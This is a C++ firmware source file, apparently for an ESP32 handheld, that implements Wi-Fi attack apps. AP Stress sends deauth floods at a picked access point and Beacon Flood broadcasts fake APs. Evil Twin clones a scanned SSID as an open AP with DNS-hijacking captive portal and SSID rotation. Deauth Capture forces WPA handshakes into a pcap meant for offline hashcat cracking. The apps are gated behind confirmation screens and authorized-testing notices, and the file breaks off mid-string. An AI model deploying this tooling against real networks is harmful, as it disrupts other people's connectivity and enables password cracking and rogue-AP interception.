// Red-team active Wi-Fi tools, ported into the modular app layout. These TRANSMIT (deauth frames,
// fake beacons, a cloned SoftAP, handshake-prompting deauths); every one gates behind an on-screen
// CONFIRM. For a network you own or are explicitly authorized to test. TX path is in wifiattack.cpp;
// handshake capture reuses the pmkid.cpp engine.
#include "app_wifiwar.h"
#include "app_common.h"
#include "wifiattack.h"
#include "pmkid.h"
#include "eapol_parse.h"
#include "wpa_crack.h"
#include "pcap.h"
#include "portal.h"
#include <WebServer.h>
#include <DNSServer.h>
#include <esp_wifi.h>
#include <string.h>
static const uint32_t PASSIVE_MS_PER_CH = 300;   // passive dwell per channel during a scan

// ---------- AP Stress app (red team) ----------
// Sends broadcast deauth frames at one access point to test how its clients cope with, and recover
// from, a deauth attack. TRANSMITS. For a network you own or are authorized to test only - a CONFIRM
// step stands between picking a target and sending anything. See wifiattack.cpp.

enum AsPhase { AS_PICK, AS_CONFIRM, AS_RUN };
static const int AS_ROWS = 4;
static const int AS_MAX  = 24;
struct AsAp { uint8_t bssid[6]; char ssid[33]; uint8_t channel; int8_t rssi; };
static AsAp      asAps[AS_MAX];
static int       asApCount = 0;
static int       asSel = 0, asTop = 0;
static bool      asScanning = false;
static AsPhase   asPhase = AS_PICK;
static AsAp      asTarget;
static uint32_t  asSent = 0;
static uint32_t  asLastTx = 0;
static lv_obj_t *asScr, *asHead, *asInfo, *asHint;
static lv_obj_t *asRowBox[AS_ROWS], *asRowBar[AS_ROWS], *asRowText[AS_ROWS];
static lv_obj_t *asDetail;

static void asHandleScanResult()
{
    int n = WiFi.scanComplete();
    if (n == WIFI_SCAN_RUNNING) return;
    asScanning = false;
    asApCount = 0;
    for (int i = 0; i < n && asApCount < AS_MAX; i++) {
        uint8_t *b = WiFi.BSSID(i);
        if (!b) continue;
        AsAp &a = asAps[asApCount++];
        memcpy(a.bssid, b, 6);
        String s = WiFi.SSID(i);
        snprintf(a.ssid, sizeof(a.ssid), "%s", s.length() ? uiSafe(s).c_str() : "(hidden)");
        a.channel = WiFi.channel(i);
        a.rssi = WiFi.RSSI(i);
    }
    WiFi.scanDelete();
    if (asSel >= asApCount) asSel = asApCount ? asApCount - 1 : 0;
}

static void asStopTx()
{
    if (asPhase == AS_RUN) waTxEnd();
}

static void asRefreshList()
{
    for (int r = 0; r < AS_ROWS; r++) {
        int idx = asTop + r;
        bool show = asPhase == AS_PICK && idx < asApCount;
        if (show) {
            const AsAp &a = asAps[idx];
            lv_label_set_text_fmt(asRowText[r], "#" HEX_CYAN " %2u# %s", a.channel, a.ssid);
            lv_obj_set_style_border_opa(asRowBox[r], LV_OPA_TRANSP, 0);
        } else {
            lv_label_set_text(asRowText[r], (asPhase == AS_PICK && asApCount == 0 && r == 0) ? "SCANNING..." : "");
            lv_obj_set_style_border_opa(asRowBox[r], (asPhase == AS_PICK && asApCount == 0 && r == 0) ? LV_OPA_30 : LV_OPA_TRANSP, 0);
        }
        bool sel = show && idx == asSel;
        lv_obj_set_style_bg_opa(asRowBox[r], sel ? LV_OPA_40 : LV_OPA_TRANSP, 0);
        lv_obj_set_style_bg_opa(asRowBar[r], sel ? LV_OPA_COVER : LV_OPA_TRANSP, 0);
    }
}

static void asUpdateUi()
{
    if (asPhase == AS_PICK)         lv_label_set_text(asHead, "#" HEX_CYAN " PICK TARGET#");
    else if (asPhase == AS_CONFIRM) lv_label_set_text(asHead, "#" HEX_YEL " CONFIRM#");
    else                            lv_label_set_text(asHead, "#" HEX_RED " RUNNING#");

    if (asPhase == AS_PICK)
        lv_label_set_text_fmt(asInfo, "#" HEX_DIM " APS# %u   %s", (unsigned)asApCount, asScanning ? "SCANNING" : "");
    else
        lv_label_set_text_fmt(asInfo, "#" HEX_DIM " TARGET# %s\n#" HEX_DIM " CH# %u   #" HEX_DIM " SENT# %u",
            asTarget.ssid, asTarget.channel, (unsigned)asSent);

    asRefreshList();

    if (asPhase == AS_PICK) {
        if (asApCount > 0 && asSel < asApCount) {
            const AsAp &a = asAps[asSel];
            lv_label_set_text_fmt(asDetail,
                "#" HEX_CYAN " TARGET#\n\n#" HEX_DIM " SSID#\n%s\n\n"
                "#" HEX_DIM " BSSID#\n%02X:%02X:%02X:%02X:%02X:%02X\n\n"
                "#" HEX_DIM " CH# %u   #" HEX_DIM " RSSI# %d\n\n"
                "Press to pick this AP.",
                a.ssid, a.bssid[0], a.bssid[1], a.bssid[2], a.bssid[3], a.bssid[4], a.bssid[5], a.channel, a.rssi);
        } else {
            lv_label_set_text(asDetail, "#" HEX_DIM " SCANNING#\n\nLooking for access points. Scroll to your own AP and press to pick it.");
        }
    } else if (asPhase == AS_CONFIRM) {
        lv_label_set_text_fmt(asDetail,
            "#" HEX_RED " THIS TRANSMITS#\n\n"
            "Will send broadcast deauth frames to:\n\n#" HEX_YEL " %s#\nch %u\n\n"
            "Only do this to a network you own or are authorized to test.\n\n"
            "Press to START.\nBackspace to cancel.",
            asTarget.ssid, asTarget.channel);
    } else {
        lv_label_set_text_fmt(asDetail,
            "#" HEX_RED " SENDING#\n\n"
            "Broadcast deauth to\n#" HEX_YEL " %s# (ch %u).\n\n"
            "#" HEX_DIM " FRAMES SENT# %u\n\n"
            "Press or S to stop.",
            asTarget.ssid, asTarget.channel, (unsigned)asSent);
    }
}

void asBuildUi()
{
    asScr = themeNewScreen();
    themeAddBgLeft(asScr);

    asHead = lv_label_create(asScr);
    lv_label_set_recolor(asHead, true);
    lv_obj_set_style_text_font(asHead, &lv_font_montserrat_20, 0);
    lv_obj_align(asHead, LV_ALIGN_TOP_LEFT, 5, 4);
    themeBar(asScr, 5, 31, 120, 2, C_CYAN, LV_OPA_COVER);
    themeBar(asScr, 125, 31, 120, 1, C_MAG, LV_OPA_50);

    asInfo = lv_label_create(asScr);
    lv_label_set_recolor(asInfo, true);
    lv_obj_set_style_text_font(asInfo, &lv_font_montserrat_14, 0);
    lv_obj_set_width(asInfo, COL_W);
    lv_obj_align(asInfo, LV_ALIGN_TOP_LEFT, 5, 38);

    themeRowList(asScr, 5, 76, COL_W - 8, 30, 26, AS_ROWS, asRowBox, asRowBar, asRowText);

    asHint = lv_label_create(asScr);
    lv_obj_set_style_text_font(asHint, &lv_font_montserrat_12, 0);
    lv_obj_set_style_text_color(asHint, lv_color_hex(C_DIM), 0);
    lv_label_set_text(asHint, "WHEEL PICK   PRESS SELECT   BACK STOP");
    lv_obj_align(asHint, LV_ALIGN_BOTTOM_LEFT, 5, -5);

    themeDivider(asScr);

    lv_obj_t *panel = lv_obj_create(asScr);
    lv_obj_remove_style_all(panel);
    lv_obj_set_size(panel, MAP_W, MAP_H);
    lv_obj_set_pos(panel, MAP_X, 0);
    lv_obj_set_style_bg_color(panel, lv_color_hex(C_PANEL), 0);
    lv_obj_set_style_bg_opa(panel, LV_OPA_COVER, 0);
    lv_obj_set_style_pad_all(panel, 10, 0);

    asDetail = lv_label_create(panel);
    lv_label_set_recolor(asDetail, true);
    lv_obj_set_style_text_font(asDetail, &lv_font_montserrat_14, 0);
    lv_label_set_long_mode(asDetail, LV_LABEL_LONG_MODE_WRAP);
    lv_obj_set_width(asDetail, MAP_W - 20);
}

static void asEnter()
{
    asPhase = AS_PICK;
    asApCount = 0;
    asSel = 0;
    asTop = 0;
    asSent = 0;
    lv_screen_load(asScr);
    asUpdateUi();
}

static void asLeave()
{
    asStopTx();
    if (asScanning) { WiFi.scanDelete(); asScanning = false; }
    asPhase = AS_PICK;
}

static bool asBack()
{
    if (asPhase == AS_RUN)     { asStopTx(); asPhase = AS_PICK; asUpdateUi(); return true; }
    if (asPhase == AS_CONFIRM) { asPhase = AS_PICK; asUpdateUi(); return true; }
    return false;   // at the picker: let the menu take over
}

static void asLoop(char c, int wheel, bool press)
{
    if (asPhase == AS_PICK) {
        if (wheel && asApCount > 0) {
            asSel = ((asSel + wheel) % asApCount + asApCount) % asApCount;
            if (asSel < asTop) asTop = asSel;
            if (asSel >= asTop + AS_ROWS) asTop = asSel - AS_ROWS + 1;
        }
        if (press && asApCount > 0 && asSel < asApCount) {
            asTarget = asAps[asSel];
            asPhase = AS_CONFIRM;
        }
        if (!isWifiScanningActive()) {
            WiFi.scanNetworks(true, true, true, PASSIVE_MS_PER_CH);
            asScanning = true;
        }
    } else if (asPhase == AS_CONFIRM) {
        if (press) { asPhase = AS_RUN; asSent = 0; asLastTx = 0; waTxBegin(); }
    } else {   // AS_RUN
        if (press || c == 's' || c == 'S') { asStopTx(); asPhase = AS_PICK; }
        else {
            uint32_t now = millis();
            if (now - asLastTx >= 40) {
                asLastTx = now;
                for (int i = 0; i < 8; i++) if (waSendDeauth(asTarget.bssid, asTarget.channel, 7)) asSent++;
            }
        }
    }

    static uint32_t lastUi = 0;
    if (millis() - lastUi > 300) { lastUi = millis(); asUpdateUi(); }
}

// ---------- Beacon Flood app (red team) ----------
// Broadcasts a crowd of fake beacon frames so nearby devices and scanners see bogus access points - a
// stress test for client and scanner behaviour. TRANSMITS; a CONFIRM step gates it. Own testing only.

enum BfPhase { BF_CONFIRM, BF_RUN };
static const int BF_FAKE = 16;
struct BfAp { char ssid[20]; uint8_t bssid[6]; uint8_t channel; };
static BfAp      bfAps[BF_FAKE];
static BfPhase   bfPhase = BF_CONFIRM;
static uint32_t  bfSent = 0;
static uint32_t  bfLastTx = 0;
static lv_obj_t *bfScr, *bfHead, *bfInfo, *bfHint, *bfDetail;

static void bfRegen()
{
    static const char *WORDS[8] = {"Free WiFi", "Guest", "Lobby", "Airport", "Cafe", "Hotel", "Lounge", "Public"};
    for (int i = 0; i < BF_FAKE; i++) {
        snprintf(bfAps[i].ssid, sizeof(bfAps[i].ssid), "%s %02lX", WORDS[i % 8], random(256));
        for (int k = 0; k < 6; k++) bfAps[i].bssid[k] = (uint8_t)random(256);
        bfAps[i].bssid[0] = (bfAps[i].bssid[0] & 0xFE) | 0x02;   // locally administered, unicast
        bfAps[i].channel = 1 + (uint8_t)random(11);
    }
}

static void bfUpdateUi()
{
    lv_label_set_text(bfHead, bfPhase == BF_RUN ? "#" HEX_RED " FLOODING#" : "#" HEX_YEL " CONFIRM#");
    lv_label_set_text_fmt(bfInfo, "#" HEX_DIM " FAKE APS# %u   #" HEX_DIM " SENT# %u", (unsigned)BF_FAKE, (unsigned)bfSent);

    if (bfPhase == BF_CONFIRM) {
        lv_label_set_text_fmt(bfDetail,
            "#" HEX_RED " THIS TRANSMITS#\n\n"
            "Broadcasts %u fake access points across channels 1-11, renaming them as it goes.\n\n"
            "This is noisy and fills nearby scanners. Only run it where you are authorized to test.\n\n"
            "Press to START.\nBackspace to cancel.",
            (unsigned)BF_FAKE);
    } else {
        lv_label_set_text_fmt(bfDetail,
            "#" HEX_RED " FLOODING#\n\n"
            "Sending %u fake beacons across channels 1-11.\n\n"
            "#" HEX_DIM " BEACONS SENT# %u\n\n"
            "Press or S to stop.",
            (unsigned)BF_FAKE, (unsigned)bfSent);
    }
}

void bfBuildUi()
{
    bfScr = themeNewScreen();
    themeAddBgLeft(bfScr);

    bfHead = lv_label_create(bfScr);
    lv_label_set_recolor(bfHead, true);
    lv_obj_set_style_text_font(bfHead, &lv_font_montserrat_20, 0);
    lv_obj_align(bfHead, LV_ALIGN_TOP_LEFT, 5, 4);
    themeBar(bfScr, 5, 31, 120, 2, C_CYAN, LV_OPA_COVER);
    themeBar(bfScr, 125, 31, 120, 1, C_MAG, LV_OPA_50);

    bfInfo = lv_label_create(bfScr);
    lv_label_set_recolor(bfInfo, true);
    lv_obj_set_style_text_font(bfInfo, &lv_font_montserrat_14, 0);
    lv_obj_set_width(bfInfo, COL_W);
    lv_obj_align(bfInfo, LV_ALIGN_TOP_LEFT, 5, 38);

    bfHint = lv_label_create(bfScr);
    lv_obj_set_style_text_font(bfHint, &lv_font_montserrat_12, 0);
    lv_obj_set_style_text_color(bfHint, lv_color_hex(C_DIM), 0);
    lv_label_set_text(bfHint, "PRESS START/STOP   BACK EXIT");
    lv_obj_align(bfHint, LV_ALIGN_BOTTOM_LEFT, 5, -5);

    themeDivider(bfScr);

    lv_obj_t *panel = lv_obj_create(bfScr);
    lv_obj_remove_style_all(panel);
    lv_obj_set_size(panel, MAP_W, MAP_H);
    lv_obj_set_pos(panel, MAP_X, 0);
    lv_obj_set_style_bg_color(panel, lv_color_hex(C_PANEL), 0);
    lv_obj_set_style_bg_opa(panel, LV_OPA_COVER, 0);
    lv_obj_set_style_pad_all(panel, 10, 0);

    bfDetail = lv_label_create(panel);
    lv_label_set_recolor(bfDetail, true);
    lv_obj_set_style_text_font(bfDetail, &lv_font_montserrat_14, 0);
    lv_label_set_long_mode(bfDetail, LV_LABEL_LONG_MODE_WRAP);
    lv_obj_set_width(bfDetail, MAP_W - 20);
}

static void bfStopTx()
{
    if (bfPhase == BF_RUN) waTxEnd();
}

static void bfEnter()
{
    bfPhase = BF_CONFIRM;
    bfSent = 0;
    randomSeed(micros());
    lv_screen_load(bfScr);
    bfUpdateUi();
}

static void bfLeave()
{
    bfStopTx();
    bfPhase = BF_CONFIRM;
}

static bool bfBack()
{
    if (bfPhase == BF_RUN) { bfStopTx(); bfPhase = BF_CONFIRM; bfUpdateUi(); return true; }
    return false;
}

static void bfLoop(char c, int /*wheel*/, bool press)
{
    if (bfPhase == BF_CONFIRM) {
        if (press) { bfPhase = BF_RUN; bfSent = 0; bfLastTx = 0; bfRegen(); waTxBegin(); }
    } else {   // BF_RUN
        if (press || c == 's' || c == 'S') { bfStopTx(); bfPhase = BF_CONFIRM; }
        else {
            uint32_t now = millis();
            if (now - bfLastTx >= 20) {
                bfLastTx = now;
                for (int i = 0; i < BF_FAKE; i++) if (waSendBeacon(bfAps[i].ssid, bfAps[i].bssid, bfAps[i].channel)) bfSent++;
                if ((bfSent / BF_FAKE) % 50 == 0) bfRegen();   // reshuffle names/BSSIDs periodically
            }
        }
    }

    static uint32_t lastUi = 0;
    if (millis() - lastUi > 300) { lastUi = millis(); bfUpdateUi(); }
}

// ---------- Evil Twin app (red team) ----------
// Stands up an open SoftAP cloning an SSID you pick, with a captive portal, to test whether your own
// devices auto-associate with a familiar-looking network and whether a portal can reach them. The
// portal page is a plain authorized-test notice with no sign-in (see portal.h) - this is an
// association / reachability test, not a credential-phishing tool. TRANSMITS; a CONFIRM step gates it.

enum EtPhase { ET_PICK, ET_CONFIRM, ET_RUN };
static const int ET_ROWS = 4;
static const int ET_MAX  = 24;
struct EtAp { uint8_t bssid[6]; char ssid[33]; uint8_t channel; int8_t rssi; };
static EtAp       etAps[ET_MAX];
static int        etApCount = 0;
static int        etSel = 0, etTop = 0;
static bool       etScanning = false;
static EtPhase    etPhase = ET_PICK;
static char       etSsid[33];
static uint32_t   etHits = 0;             // captive-portal page loads
static bool       etServerUp = false;
static WebServer  etServer(80);
static DNSServer  etDns;
// Multi-SSID (karma-style) mode: rotate the SoftAP through a list of your own SSIDs from
// /loot/twin_ssids.txt, one every few seconds, to see which of your networks a device will auto-join.
static bool       etListMode = false;
static char       etListSsid[12][33];
static int        etListN = 0, etListCur = 0;
static uint32_t   etListRotMs = 0;
static lv_obj_t  *etScr, *etHead, *etInfo, *etHint;
static lv_obj_t  *etRowBox[ET_ROWS], *etRowBar[ET_ROWS], *etRowText[ET_ROWS];
static lv_obj_t  *etDetail;

static void etHandleRoot()
{
    etHits++;
    etServer.send(200, "text/html", PORTAL_PAGE);
}

static void etHandleScanResult()
{
    int n = WiFi.scanComplete();
    if (n == WIFI_SCAN_RUNNING) return;
    etScanning = false;
    etApCount = 0;
    for (int i = 0; i < n && etApCount < ET_MAX; i++) {
        String s = WiFi.SSID(i);
        if (!s.length()) continue;                 // can't usefully clone a hidden SSID
        uint8_t *b = WiFi.BSSID(i);
        if (!b) continue;
        EtAp &a = etAps[etApCount++];
        memcpy(a.bssid, b, 6);
        snprintf(a.ssid, sizeof(a.ssid), "%s", uiSafe(s).c_str());
        a.channel = WiFi.channel(i);
        a.rssi = WiFi.RSSI(i);
    }
    WiFi.scanDelete();
    if (etSel >= etApCount) etSel = etApCount ? etApCount - 1 : 0;
}

static void etStartAp()
{
    WiFi.mode(WIFI_AP);
    WiFi.softAP(etSsid);                            // open network with the cloned name
    etDns.start(53, "*", WiFi.softAPIP());          // send every lookup to our portal
    etServer.on("/", etHandleRoot);
    etServer.onNotFound(etHandleRoot);
    etServer.begin();
    etServerUp = true;
    etHits = 0;
}

static void etStopAp()
{
    if (!etServerUp) return;
    etServer.stop();
    etDns.stop();
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_STA);
    etServerUp = false;
}

static void etRefreshList()
{
    for (int r = 0; r < ET_ROWS; r++) {
        int idx = etTop + r;
        bool show = etPhase == ET_PICK && idx < etApCount;
        if (show) {
            const EtAp &a = etAps[idx];
            lv_label_set_text_fmt(etRowText[r], "#" HEX_CYAN " %2u# %s", a.channel, a.ssid);
            lv_obj_set_style_border_opa(etRowBox[r], LV_OPA_TRANSP, 0);
        } else {
            lv_label_set_text(etRowText[r], (etPhase == ET_PICK && etApCount == 0 && r == 0) ? "SCANNING..." : "");
            lv_obj_set_style_border_opa(etRowBox[r], (etPhase == ET_PICK && etApCount == 0 && r == 0) ? LV_OPA_30 : LV_OPA_TRANSP, 0);
        }
        bool sel = show && idx == etSel;
        lv_obj_set_style_bg_opa(etRowBox[r], sel ? LV_OPA_40 : LV_OPA_TRANSP, 0);
        lv_obj_set_style_bg_opa(etRowBar[r], sel ? LV_OPA_COVER : LV_OPA_TRANSP, 0);
    }
}

static void etUpdateUi()
{
    if (etPhase == ET_PICK)         lv_label_set_text(etHead, "#" HEX_CYAN " PICK SSID#");
    else if (etPhase == ET_CONFIRM) lv_label_set_text(etHead, "#" HEX_YEL " CONFIRM#");
    else if (etListMode)            lv_label_set_text_fmt(etHead, "#" HEX_RED " LIST %d/%d#", etListCur + 1, etListN);
    else                            lv_label_set_text(etHead, "#" HEX_RED " TWIN UP#");

    if (etPhase == ET_PICK)
        lv_label_set_text_fmt(etInfo, "#" HEX_DIM " APS# %u   %s", (unsigned)etApCount, etScanning ? "SCANNING" : "");
    else
        lv_label_set_text_fmt(etInfo, "#" HEX_DIM " SSID# %s\n#" HEX_DIM " JOINED# %u   #" HEX_DIM " HITS# %u",
            etSsid, (unsigned)(etServerUp ? WiFi.softAPgetStationNum() : 0), (unsigned)etHits);

    etRefreshList();

    if (etPhase == ET_PICK) {
        if (etApCount > 0 && etSel < etApCount) {
            const EtAp &a = etAps[etSel];
            lv_label_set_text_fmt(etDetail,
                "#" HEX_CYAN " CLONE THIS#\n\n#" HEX_DIM " SSID#\n%s\n\n#" HEX_DIM " CH# %u   #" HEX_DIM " RSSI# %d\n\n"
                "Press to clone this name as an open AP with a captive portal.",
                a.ssid, a.channel, a.rssi);
        } else {
            lv_label_set_text(etDetail, "#" HEX_DIM " SCANNING#\n\nScroll to your own SSID and press to clone it.");
        }
    } else if (etPhase == ET_CONFIRM) {
        lv_label_set_text_fmt(etDetail,
            "#" HEX_RED " THIS TRANSMITS#\n\n"
            "Will broadcast an open AP named:\n\n#" HEX_YEL " %s#\n\n"
            "with a captive portal (a plain test notice, no sign-in). Only for a network / devices you own or are authorized to test.\n\n"
            "Press to START.\nBackspace to cancel.",
            etSsid);
    } else {
        lv_label_set_text_fmt(etDetail,
            "#" HEX_RED " TWIN RUNNING#\n\n"
            "Open AP #" HEX_YEL " %s#\n\n"
            "#" HEX_DIM " CLIENTS JOINED# %u\n"
            "#" HEX_DIM " PORTAL LOADS# %u\n\n"
            "Press or S to stop.",
            etSsid, (unsigned)(etServerUp ? WiFi.softAPgetStationNum() : 0), (unsigned)etHits);
    }
}

void etBuildUi()
{
    etScr = themeNewScreen();
    themeAddBgLeft(etScr);

    etHead = lv_label_create(etScr);
    lv_label_set_recolor(etHead, true);
    lv_obj_set_style_text_font(etHead, &lv_font_montserrat_20, 0);
    lv_obj_align(etHead, LV_ALIGN_TOP_LEFT, 5, 4);
    themeBar(etScr, 5, 31, 120, 2, C_CYAN, LV_OPA_COVER);
    themeBar(etScr, 125, 31, 120, 1, C_MAG, LV_OPA_50);

    etInfo = lv_label_create(etScr);
    lv_label_set_recolor(etInfo, true);
    lv_obj_set_style_text_font(etInfo, &lv_font_montserrat_14, 0);
    lv_obj_set_width(etInfo, COL_W);
    lv_obj_align(etInfo, LV_ALIGN_TOP_LEFT, 5, 38);

    themeRowList(etScr, 5, 76, COL_W - 8, 30, 26, ET_ROWS, etRowBox, etRowBar, etRowText);

    etHint = lv_label_create(etScr);
    lv_obj_set_style_text_font(etHint, &lv_font_montserrat_12, 0);
    lv_obj_set_style_text_color(etHint, lv_color_hex(C_DIM), 0);
    lv_label_set_text(etHint, "WHEEL PICK   PRESS/L SELECT   BACK");
    lv_obj_align(etHint, LV_ALIGN_BOTTOM_LEFT, 5, -5);

    themeDivider(etScr);

    lv_obj_t *panel = lv_obj_create(etScr);
    lv_obj_remove_style_all(panel);
    lv_obj_set_size(panel, MAP_W, MAP_H);
    lv_obj_set_pos(panel, MAP_X, 0);
    lv_obj_set_style_bg_color(panel, lv_color_hex(C_PANEL), 0);
    lv_obj_set_style_bg_opa(panel, LV_OPA_COVER, 0);
    lv_obj_set_style_pad_all(panel, 10, 0);

    etDetail = lv_label_create(panel);
    lv_label_set_recolor(etDetail, true);
    lv_obj_set_style_text_font(etDetail, &lv_font_montserrat_14, 0);
    lv_label_set_long_mode(etDetail, LV_LABEL_LONG_MODE_WRAP);
    lv_obj_set_width(etDetail, MAP_W - 20);
}

static void etLoadList()
{
    etListN = 0;
    if (!sdOk) return;
    File f = SD.open("/loot/twin_ssids.txt", FILE_READ);
    if (!f) return;
    while (f.available() && etListN < 12) {
        String line = f.readStringUntil('\n');
        line.trim();
        if (line.length() >= 1 && line.length() <= 32) snprintf(etListSsid[etListN++], 33, "%s", line.c_str());
    }
    f.close();
}

static void etEnter()
{
    etPhase = ET_PICK;
    etApCount = 0;
    etSel = 0;
    etTop = 0;
    etHits = 0;
    etListMode = false;
    lv_screen_load(etScr);
    etUpdateUi();
}

static void etLeave()
{
    etStopAp();
    if (etScanning) { WiFi.scanDelete(); etScanning = false; }
    etPhase = ET_PICK;
}

static bool etBack()
{
    if (etPhase == ET_RUN)     { etStopAp(); etPhase = ET_PICK; etUpdateUi(); return true; }
    if (etPhase == ET_CONFIRM) { etPhase = ET_PICK; etUpdateUi(); return true; }
    return false;
}

static void etLoop(char c, int wheel, bool press)
{
    if (etPhase == ET_PICK) {
        if (wheel && etApCount > 0) {
            etSel = ((etSel + wheel) % etApCount + etApCount) % etApCount;
            if (etSel < etTop) etTop = etSel;
            if (etSel >= etTop + ET_ROWS) etTop = etSel - ET_ROWS + 1;
        }
        if (press && etApCount > 0 && etSel < etApCount) {
            snprintf(etSsid, sizeof(etSsid), "%s", etAps[etSel].ssid);
            etListMode = false;
            etPhase = ET_CONFIRM;
        }
        if (c == 'l' || c == 'L') {               // rotate through your own SSID list instead
            etLoadList();
            if (etListN > 0) { etListCur = 0; etListMode = true; snprintf(etSsid, sizeof(etSsid), "%s", etListSsid[0]); etPhase = ET_CONFIRM; }
            else toast("#" HEX_YEL " NO /loot/twin_ssids.txt#");
        }
        if (!isWifiScanningActive()) {
            WiFi.scanNetworks(true, true, true, PASSIVE_MS_PER_CH);
            etScanning = true;
        }
    } else if (etPhase == ET_CONFIRM) {
        if (press) { etStartAp(); etListRotMs = millis(); etPhase = ET_RUN; }
    } else {   // ET_RUN
        if (press || c == 's' || c == 'S') { etStopAp(); etPhase = ET_PICK; }
        else {
            etDns.processNextRequest();
            etServer.handleClient();
            if (etListMode && etListN > 1 && millis() - etListRotMs > 8000) {   // rotate SSID every 8s
                etListRotMs = millis();
                etListCur = (etListCur + 1) % etListN;
                snprintf(etSsid, sizeof(etSsid), "%s", etListSsid[etListCur]);
                WiFi.softAP(etSsid);              // reconfigure the SoftAP to the next name
            }
        }
    }

    static uint32_t lastUi = 0;
    if (millis() - lastUi > 300) { lastUi = millis(); etUpdateUi(); }
}

// ---------- Deauth Capture app (red team) ----------
// Picks an AP, captures its beacons and EAPOL frames to an SD .pcap, and periodically sends broadcast
// deauth frames so associated clients reconnect - forcing the WPA 4-way handshake back onto the air so
// it lands in the capture. This is the deauth + handshake-capture workflow (PMKID Cap, by contrast, is
// clientless). Nothing is cracked on-device: take the .pcap to a PC with hcxpcapngtool + hashcat.
// TRANSMITS; a CONFIRM step gates it. Reuses the PMKID capture engine (pmkid.cpp) and the deauth
// injector (wifiattack.cpp). Only for a network you own or are authorized to test.

enum DcPhase { DC_PICK, DC_CONFIRM, DC_RUN };
static const int DC_ROWS = 4;
static const int DC_MAX  = 24;
struct DcAp { uint8_t bssid[6]; char ssid[33]; uint8_t channel; int8_t rssi; };
static DcAp       dcAps[DC_MAX];
static int        dcApCount = 0, dcSel = 0, dcTop = 0;
static bool       dcScanning = false;
static DcPhase    dcPhase = DC_PICK;
static DcAp       dcTarget;
static File       dcFile;
static char       dcName[40];
static uint32_t   dcBeacons = 0, dcEapol = 0;
static uint32_t   dcLastDeauth = 0, dcDeauthSent = 0;
static lv_obj_t  *dcScr, *dcHead, *dcInfo, *dcHint;
static lv_obj_t  *dcRowBox[DC_ROWS], *dcRowBar[DC_ROWS], *dcRowText[DC_ROWS];
static lv_obj_t  *dcDetail;

static void dcHandleScanResult()
{
    int n = WiFi.scanComplete();
    if (n == WIFI_SCAN_RUNNING) return;
    dcScanning = false;
    dcApCount = 0;
    for (int i = 0; i < n && dcApCount < DC_MAX; i++) {
        uint8_t *b = WiFi.BSSID(i);
        if (!b) continue;
        DcAp &a = dcAps[dcApCount++];
        memcpy(a.bssid, b, 6);
        String s = WiFi.SSID(i);
        snprintf(a.ssid, sizeof(a.ssid), "%s", s.length() ? uiSafe(s).c_str() : "(hidden)");
        a.channel = WiFi.channel(i);
        a.rssi = WiFi.RSSI(i);
    }
    WiFi.scanDelete();
    if (dcSel >= dcApCount) dcSel = dcApCount ? dcApCount - 1 : 0;
}

static void dcOpenFile()
{
    dcBeacons = 0;
    dcEapol = 0;
    dcName[0] = 0;
    if (!sdOk) { dcFile = File(); return; }
    SD.mkdir("/loot/handshakes");
    for (int i = 1; i < 10000; i++) {
        snprintf(dcName, sizeof(dcName), "/loot/handshakes/catch-%04d.pcap", i);
        if (!SD.exists(dcName)) break;
    }
    dcFile = SD.open(dcName, FILE_WRITE);
    if (dcFile) {
        uint8_t g[PCAP_GLOBAL_LEN];
        pcapGlobalHeader(g, 2048, PCAP_DLT_IEEE802_11);
        dcFile.write(g, PCAP_GLOBAL_LEN);
    }
}

static void dcStartRun()
{
    dcOpenFile();
    pmkStartCapture(dcTarget.bssid, dcTarget.channel);
    dcLastDeauth = 0;
    dcDeauthSent = 0;
}

static void dcStopRun()
{
    pmkStopCapture();
    if (dcFile) { dcFile.flush(); dcFile.close(); dcFile = File(); }
}

static void dcRefreshList()
{
    for (int r = 0; r < DC_ROWS; r++) {
        int idx = dcTop + r;
        bool show = dcPhase == DC_PICK && idx < dcApCount;
        if (show) {
            const DcAp &a = dcAps[idx];
            lv_label_set_text_fmt(dcRowText[r], "#" HEX_CYAN " %2u# %s", a.channel, a.ssid);
            lv_obj_set_style_border_opa(dcRowBox[r], LV_OPA_TRANSP, 0);
        } else {
            lv_label_set_text(dcRowText[r], (dcPhase == DC_PICK && dcApCount == 0 && r == 0) ? "SCANNING..." : "");
            lv_obj_set_style_border_opa(dcRowBox[r], (dcPhase == DC_PICK && dcApCount == 0 && r == 0) ? LV_OPA_30 : LV_OPA_TRANSP, 0);
        }
        bool sel = show && idx == dcSel;
        lv_obj_set_style_bg_opa(dcRowBox[r], sel ? LV_OPA_40 : LV_OPA_TRANSP, 0);
        lv_obj_set_style_bg_opa(dcRowBar[r], sel ? LV_OPA_COVER : LV_OPA_TRANSP, 0);
    }
}

static void dcUpdateUi()
{
    if (dcPhase == DC_PICK)         lv_label_set_text(dcHead, "#" HEX_CYAN " PICK TARGET#");
    else if (dcPhase == DC_CONFIRM) lv_label_set_text(dcHead, "#" HEX_YEL " CONFIRM#");
    else if (dcEapol >= 4)          lv_label_set_text(dcHead, "#" HEX_GREEN " GOT EAPOL#");
    else                            lv_label_set_text(dcHead, "#" HEX_RED " CAPTURING#");

    if (dcPhase == DC_PICK)
        lv_label_set_text_fmt(dcInfo, "#" HEX_DIM " APS# %u   %s", (unsigned)dcApCount, dcScanning ? "SCANNING" : "");
    else
        lv_label_set_text_fmt(dcInfo,
            "#" HEX_DIM " TGT# %s  CH %u\n#" HEX_DIM " BCN# %u  #" HEX_DIM " EAPOL# %u  #" HEX_DIM " DEA# %u",
            dcTarget.ssid, dcTarget.channel, (unsigned)dcBeacons, (unsigned)dcEapol, (unsigned)dcDeauthSent);

    dcRefreshList();

    if (dcPhase == DC_PICK) {
        if (dcApCount > 0 && dcSel < dcApCount) {
            const DcAp &a = dcAps[dcSel];
            lv_label_set_text_fmt(dcDetail,
                "#" HEX_CYAN " TARGET#\n\n#" HEX_DIM " SSID#\n%s\n\n"
                "#" HEX_DIM " BSSID#\n%02X:%02X:%02X:%02X:%02X:%02X\n\n#" HEX_DIM " CH# %u   #" HEX_DIM " RSSI# %d\n\n"
                "Press to pick this AP.",
                a.ssid, a.bssid[0], a.bssid[1], a.bssid[2], a.bssid[3], a.bssid[4], a.bssid[5], a.channel, a.rssi);
        } else {
            lv_label_set_text(dcDetail, "#" HEX_DIM " SCANNING#\n\nScroll to your own AP and press to pick it.");
        }
    } else if (dcPhase == DC_CONFIRM) {
        lv_label_set_text_fmt(dcDetail,
            "#" HEX_RED " THIS TRANSMITS#\n\n"
            "Captures the handshake of:\n\n#" HEX_YEL " %s# (ch %u)\n\n"
